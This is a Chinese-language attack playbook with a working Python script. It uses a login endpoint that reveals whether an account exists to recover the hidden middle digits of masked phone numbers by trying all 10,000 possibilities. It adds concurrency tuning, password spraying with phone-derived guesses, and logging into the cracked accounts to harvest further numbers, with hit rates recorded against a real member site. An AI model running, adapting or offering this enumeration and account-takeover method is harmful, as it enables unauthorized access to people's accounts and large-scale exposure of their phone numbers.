# 打码号中间 4 位定位器（mask → plaintext locator）

配套 §5.5。适用：团队/下级接口只回 `137****5562`，且登录口能区分「账号不存在」与「口令错」。

## 1. 前置：登录口三态自测（必做，5 分钟）

动手前必须先证明 oracle 成立，否则 10,000 次枚举全是噪声：

| 输入 | 预期回显 | 含义 |
|---|---|---|
| 确认存在的号 + 确认错的口令 | `密码不正确` / `密码错误` | **oracle 成立：号存在** |
| 确认不存在的号 + 任意口令 | `账户不正确` / `用户不存在` | 号不存在 |
| 已知密的测试号 + 对的口令 | `code=1` / `token` | 登录成功 |

再量吞吐（决定并发）：连发 20 次计时。

- 118 req/s、无验证码、无锁定 → 可以 8×12 并发。
- 1 次/2s、或第 N 发后转 429/`登录过快` → 串行 + 退避，别开线程。
- 出现验证码 → 本方法成本翻倍，先上 OCR 或换面。

**关键**：判据只认「口令错」三个字，**不要**写成 `if resp.get('code') == 1`。这是本方法唯一会致命写错的地方。

## 2. 脚本骨架

```python
# mask_locate.py —— 打码号中间4位定位（命中即停）
import requests, itertools, threading, queue, json, sys, time

BASE = "https://<target>"
EP   = "/api/user/login"
HDR  = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}

EXIST_TOKENS = ("密码不正确", "密码错误")      # ← 命中判据：证明号存在
MISS_TOKENS  = ("账户不正确", "用户不存在")

def locate(masked, sess=None, gap=0.0):
    """masked 形如 137****5562 → 返回明文号或 None"""
    head, tail = masked.split('****')
    s = sess or requests.Session()
    for mid in range(10000):
        cand = f"{head}{mid:04d}{tail}"
        try:
            r = s.post(BASE + EP, json={"username": cand, "password": "__pw_probe__"},
                       headers=HDR, timeout=8, verify=False)
        except Exception:
            continue
        body = r.text
        if any(t in body for t in EXIST_TOKENS):
            return cand                     # ← 命中即返回，不继续磨
        if any(t in body for t in MISS_TOKENS):
            continue
        # 出现了不认识的第三态 → 记下来人工看（限流/验证码/WAF）
        print("[?]", cand, r.status_code, body[:120], file=sys.stderr)
    return None

def run(pool, workers=12, per_thread_gap=0.0):
    """pool: [(masked, meta), ...]  → 写 jsonl，断点续跑"""
    q = queue.Queue()
    for item in pool: q.put(item)
    lock = threading.Lock()
    with open("mask_locate_hits.jsonl", "a", encoding="utf-8") as f:
        def worker():
            s = requests.Session()
            while True:
                try: masked, meta = q.get_nowait()
                except queue.Empty: return
                ph = locate(masked, s, per_thread_gap)
                if ph:
                    with lock:
                        f.write(json.dumps({**meta, "masked": masked, "phone": ph},
                                           ensure_ascii=False) + "\n"); f.flush()
                        print("[+] %s -> %s" % (masked, ph))
        ts = [threading.Thread(target=worker, daemon=True) for _ in range(workers)]
        [t.start() for t in ts]; [t.join() for t in ts]
```

## 3. 成本与调度

- 单号 = 10,000 请求。118 req/s 串行 ≈ 85 秒；8×12 并发实测 **60~96 秒**。
- 100 个号 ≈ 2 小时；排产时把 `teamNum>0`（有下级）的号排前面，只有它们能续扩散。
- 号池过万时**不要**全量跑 —— 先按团队规模排序，只跑能产出新节点的头部，跑完一轮看新增再决定第二轮。

## 4. 实测基线（2026-11-07，某资金盘会员站）

| 项 | 值 |
|---|---|
| 打码号 → 明文定位率 | **82.5%**（212 号 → 175 明文 + 49 仅存在） |
| 单号耗时 | 60~96 秒（8×12 并发） |
| 判据写错时（只认 code==1） | 3%（10 号 258 秒全空） |
| 登录口吞吐 | 118 req/s，无验证码无锁定 |
| 手机后 6 位即口令 | 1,547 号 × 8 候选 → 133 秒命中 38（2.5%） |
| rockyou top100 + 中文 40 条 | 221,760 次 → **0 命中** |

## 5. 命中之后

1. 明文号 → 跑 §3 口令分层（后 6 位 / 后 8 位 / 全号 / `123456`）。
2. 登进去 → 拉团队（`level=1..3`）→ 新打码号入队。
3. 连续一轮 0 新增 = 收敛，收网写报告，别继续空转。
